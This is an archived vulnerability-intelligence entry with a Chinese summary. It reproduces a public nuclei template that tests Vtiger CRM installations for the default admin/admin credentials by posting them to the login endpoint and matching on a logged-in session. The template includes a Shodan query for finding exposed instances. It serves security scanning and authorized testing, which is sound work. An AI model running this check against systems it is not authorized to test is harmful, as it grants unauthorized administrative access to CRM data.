---
title: 'vtigercrm-default-login: Vtiger CRM - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Vtiger CRM
published: '2025-11-21'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/vtigercrm-default-login.yaml
biupoc_url: https://poc.biu.life/ti/GCaz_zmpBlskSOVtpuoYdZREhUUyz_MwtMpeSuS79o8m3yWJ7Lqkp0vbjfs47Om_jmRXsNXIH7t53cByMDyQYyA
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/vtigercrm-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/projectdiscovery/nuclei-templates/releases
- https://vicidial.org/VICIDIALforum/viewtopic.php?t=15731
- https://discussions.vtiger.com/discussion/3507/default-password-when-you-create-new-vtiger-crm-user
- https://support.websoft9.com/en/docs/1.0/vtiger
- https://www.vicidial.org/VICIDIALforum/viewtopic.php?t=8779
- https://cve.imfht.com/poc_detail/81a50e50d3616d25f5ff02b731f84ac3517fcb74
---

# vtigercrm-default-login: Vtiger CRM - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GCaz_zmpBlskSOVtpuoYdZREhUUyz_MwtMpeSuS79o8m3yWJ7Lqkp0vbjfs47Om_jmRXsNXIH7t53cByMDyQYyA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Vtiger CRM
- **收录日期**：2025-11-21
- **PoC 状态**：Public

## 描述

Detected a Vtiger CRM instance that enabled default admin credentials.

## PoC

```yaml
id: vtigercrm-default-login

info:
  name: Vtiger CRM - Default Login
  author: icarot
  severity: high
  description: |
    Detected a Vtiger CRM instance that enabled default admin credentials.
  reference:
    - https://github.com/vtiger-crm/vtigercrm
    - https://code.vtiger.com/vtiger/vtigercrm
  metadata:
    verified: true
    max-request: 2
    shodan-query: html:"Powered by vtiger CRM"
  tags: default-login,vtiger,vtiger_crm,vuln

variables:
  username: admin
  password: admin

http:
  - raw:
      - |
        POST /index.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        module=Users&action=Authenticate&return_module=Users&return_action=Login&user_name={{username}}&user_password={{password}}

      - |
        GET /index.php?action=index&module=Home HTTP/1.1
        Host: {{Hostname}}

    host-redirects: true
    max-redirects: 2
    matchers:
      - type: dsl
        dsl:
          - 'status_code_2 == 200'
          - 'contains(header_1, "PHPSESSID=")'
          - 'contains_all(body_2, "home", "index.php?module=Emails&action=index")'
        condition: and
# digest: 490a00463044022003eed628cd4e8d821e4482edc4b3ebcfbdb21b13d57388ea7aca2bff48c0b37002206800fb0c90b4bd8dcf2a0dfe69ceb60846e63c2472539c6f3076c659a80dadbd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vtigercrm-default-login-vtiger-crm-default-login.yaml`](../../pocs/2025/2025_vtigercrm-default-login-vtiger-crm-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/vtigercrm-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/vtigercrm-default-login.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://github.com/projectdiscovery/nuclei-templates/releases
- https://vicidial.org/VICIDIALforum/viewtopic.php?t=15731
- https://discussions.vtiger.com/discussion/3507/default-password-when-you-create-new-vtiger-crm-user
- https://support.websoft9.com/en/docs/1.0/vtiger
- https://www.vicidial.org/VICIDIALforum/viewtopic.php?t=8779
- https://cve.imfht.com/poc_detail/81a50e50d3616d25f5ff02b731f84ac3517fcb74
